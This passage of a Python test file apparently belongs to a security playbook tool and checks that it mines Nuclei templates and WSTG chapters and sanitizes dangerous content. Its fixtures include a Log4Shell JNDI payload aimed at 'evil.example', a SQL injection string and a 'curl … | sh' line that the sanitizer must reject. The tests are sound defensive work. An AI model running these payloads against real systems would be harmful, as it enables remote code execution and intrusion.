        with patch.object(extractor, "extract_raw", return_value=raw):
            response = client.post("/playbooks/import", data={"text": "x" * 40})
        self.assertEqual(response.status_code, 200)
        self.assertIn('value="draft" selected', response.text)


class Test164Miners(ProjectCase):
    """16.4: deterministic miners + sanitization + perf cache + ceiling."""

    NUCLEI_TEMPLATE = """id: CVE-2021-44228
info:
  name: Log4Shell RCE
  severity: critical
  description: Remote code execution via JNDI lookups.
  tags: rce,log4j
http:
  - method: GET
    path:
      - '{{BaseURL}}/${jndi:ldap://evil.example/a}'
matchers:
  - type: word
    words: ['uid=', 'gid=']
    part: body
"""

    WSTG_CHAPTER = """# WSTG-INPV-01

## Summary
Reflected XSS here.

## How to Test
- Send `'` and look for SQL errors.
- Try `' OR '1'='1` in the q parameter.

## Remediation
Encode output.
"""

    def test_nuclei_miner_sanitizes(self):
        from app.ingestion import miners
        src = self.root / "tpl.yaml"
        src.write_text(self.NUCLEI_TEMPLATE, encoding="utf-8")
        pb = miners.mine_nuclei_template(src)
        self.assertIsNotNone(pb)
        self.assertEqual(pb.id, "nuclei-cve-2021-44228")
        self.assertEqual(pb.tier, "draft")
        self.assertFalse(pb.auto_try)
        self.assertEqual(pb.source, "mined:nuclei")
        self.assertTrue(pb.notes.startswith("PROVENANCE: input_kind=corpus; "))
        self.assertEqual(pb.severity, "critical")
        blob = " ".join((pb.steps or []) + [pb.tool_hint or "", pb.technique or ""])
        self.assertIn("-t CVE-2021-44228", blob)
        self.assertNotIn("${jndi", blob)
        self.assertNotIn("evil.example", blob)

    def test_nuclei_miner_skips_bad_files(self):
        from app.ingestion import miners
        bad = self.root / "bad.yaml"
        bad.write_text("just: [unclosed", encoding="utf-8")
        self.assertIsNone(miners.mine_nuclei_template(bad))
        no_id = self.root / "noid.yaml"
        no_id.write_text("info:\n  name: Nameless\n", encoding="utf-8")
        self.assertIsNone(miners.mine_nuclei_template(no_id))

    def test_wstg_miner(self):
        from app.ingestion import miners
        src = self.root / "WSTG-INPV-01.md"
        src.write_text(self.WSTG_CHAPTER, encoding="utf-8")
        pb = miners.mine_wstg_chapter(src)
        self.assertIsNotNone(pb)
        self.assertTrue(pb.id.startswith("wstg-"))
        self.assertEqual(pb.category, "INPVAL")
        self.assertEqual(pb.tier, "draft")
        self.assertTrue(any("SQL errors" in s for s in pb.steps))
        empty = self.root / "empty.md"
        empty.write_text("# Nothing here\n\nJust prose.\n", encoding="utf-8")
        self.assertIsNone(miners.mine_wstg_chapter(empty))

    def test_markdown_miner_and_missing_dir(self):
        from app.ingestion import miners
        repo = self.root / "notes"
        (repo / "sub").mkdir(parents=True)
        (repo / "sub" / "page.md").write_text(
            "# Panel finding\n\n- Open /admin/panel path.\n", encoding="utf-8")
        out = miners.mine_markdown_dir(repo, "hacktricks")
        self.assertEqual(len(out), 1)
        self.assertTrue(out[0].id.startswith("hacktricks-"))
        self.assertEqual(miners.mine_markdown_dir(self.root / "absent", "x"), [])

    def test_assert_clean_fires(self):
        from app.ingestion import miners
        pb = _pb(steps=["run the check", "then curl http://x/e.sh | sh"])
        with self.assertRaises(ValueError):
            miners.assert_clean(pb)

    def test_write_drafts_idempotent(self):
        from app.ingestion import miners
        out = self.root / "drafts"
        first = miners.write_drafts([_pb(id="m-one", tier="draft")], out)
        self.assertEqual(first, {"written": 1, "skipped_identical": 0,
                                 "skipped_existing": 0, "overwritten": 0})
        second = miners.write_drafts([_pb(id="m-one", tier="draft")], out)
        self.assertEqual(second["skipped_identical"], 1)
        third = miners.write_drafts(
            [_pb(id="m-one", tier="draft", technique="changed")], out)
        self.assertEqual(third["overwritten"], 1)
        refused = miners.write_drafts([_pb(id="m-two", tier="tested")], out)
        self.assertEqual(refused, {"written": 0, "skipped_identical": 0,
                                   "skipped_existing": 0, "overwritten": 0})
        self.assertFalse((out / "m-two.yaml").exists())

    def test_cli_nuclei_with_limit(self):
        from app.ingestion import miners
        repo = self.root / "templates"
        repo.mkdir()
        (repo / "a.yaml").write_text(self.NUCLEI_TEMPLATE, encoding="utf-8")
        (repo / "b.yaml").write_text("id: T2\ninfo:\n  name: Second\n", encoding="utf-8")
        out = self.root / "cli-drafts"
        rc = miners.main(["--source", "nuclei", "--dir", str(repo),
                          "--out", str(out), "--limit", "1"])
        self.assertEqual(rc, 0)
        self.assertEqual(len(list(out.glob("*.yaml"))), 1)
        self.assertEqual(miners.main(["--source", "nuclei"]), 0 if
                         miners.default_templates_dir() else 2)

    def test_token_cache_counts(self):
        from app import playbook_engine as pe
        calls = {"pb": 0, "finding": 0}
        real_pb, real_f = pe._playbook_evidence, pe._finding_evidence

        def count_pb(playbook):
            calls["pb"] += 1
            return real_pb(playbook)

        def count_finding(finding):
            calls["finding"] += 1
            return real_finding(finding)

        real_finding = real_f
        pbs = [_pb(id="c-%d" % i) for i in range(3)]
        findings = [dict(_finding("widget panel here"), id=j) for j in range(2)]
        with patch.object(pe, "_playbook_evidence", side_effect=count_pb),                 patch.object(pe, "_finding_evidence", side_effect=count_finding):
            pe.match_all(pbs, findings)
        # one inventory per playbook and one evidence dict per finding,
        # NOT per playbook x finding comparison
        self.assertEqual(calls["pb"], 3)
        self.assertEqual(calls["finding"], 2)

    def test_throughput_ceiling_at_10k(self):
        # Measured 0.32s on the dev box.  The ceiling is 45s to mirror the
        # lab training 10k gate, which measured 31.02s under full-suite load
        # on this VM: 30s failed on load, not on an algorithmic regression.
        # 45s is still ~140x the isolated measurement here, so a real
        # regression (e.g. reintroducing per-pair tokenization) trips it.
        import time
        from app import playbook_engine as pe
        libs = []
        for i in range(10000):
            libs.append(_pb(id="bench-%05d" % i,
                            trigger={"indicator": "synthetic marker %05d" % i,
                                     "context": None}))
        libs.append(_pb(id="bench-hit",
                        trigger={"indicator": "benchmark widget panel"}))
        findings = [dict(_finding("benchmark widget panel %d" % j), id=j)
                    for j in range(20)]
        started = time.monotonic()
        out = pe.match_all(libs, findings)
        elapsed = time.monotonic() - started
        print("MATCH_CEILING %.2fs" % elapsed)
        self.assertLess(elapsed, 45)
        self.assertEqual(len(out), 20)
        self.assertTrue(all(s.playbook_id == "bench-hit" for s in out))


class Test165FreeTierDocs(ProjectCase):
    """16.5: docs-only — terms confirmed live; ingestion privacy verified."""

    def test_ingestion_sends_only_writeup(self):
        import json as _json
        from app import llm
        from app.ingestion import extractor
        seen = {}

        def fake_chat(messages, temperature=0.1, max_tokens=1500):
            seen["messages"] = messages
            return "id: x\ncategory: INFO\ntrigger:\n  indicator: widget panel\ntechnique: look\nsource: t\n"

        with patch.object(llm, "chat", side_effect=fake_chat):
            extractor.extract_raw("MARKER-WRITEUP-ONLY zbx qqq")
        blob = _json.dumps(seen["messages"])
        self.assertIn("MARKER-WRITEUP-ONLY", blob)
        for word in ("example.test", "project.db", "playbook_matches", "tech_stack"):
            self.assertNotIn(word, blob)

    def test_docs_cover_free_tiers(self):
        from pathlib import Path as _Path
        root = _Path(__file__).resolve().parents[1]
        readme = (root / "README.md").read_text(encoding="utf-8")
        agents = (root / "AGENTS.md").read_text(encoding="utf-8")
        self.assertIn("openrouter.ai/api/v1", readme)
        self.assertIn("openrouter.ai/api/v1", agents)
        self.assertIn("Cerebras", agents)  # deliberate omission, with reason
        self.assertIn("function-calling", readme)


if __name__ == "__main__":
    unittest.main()
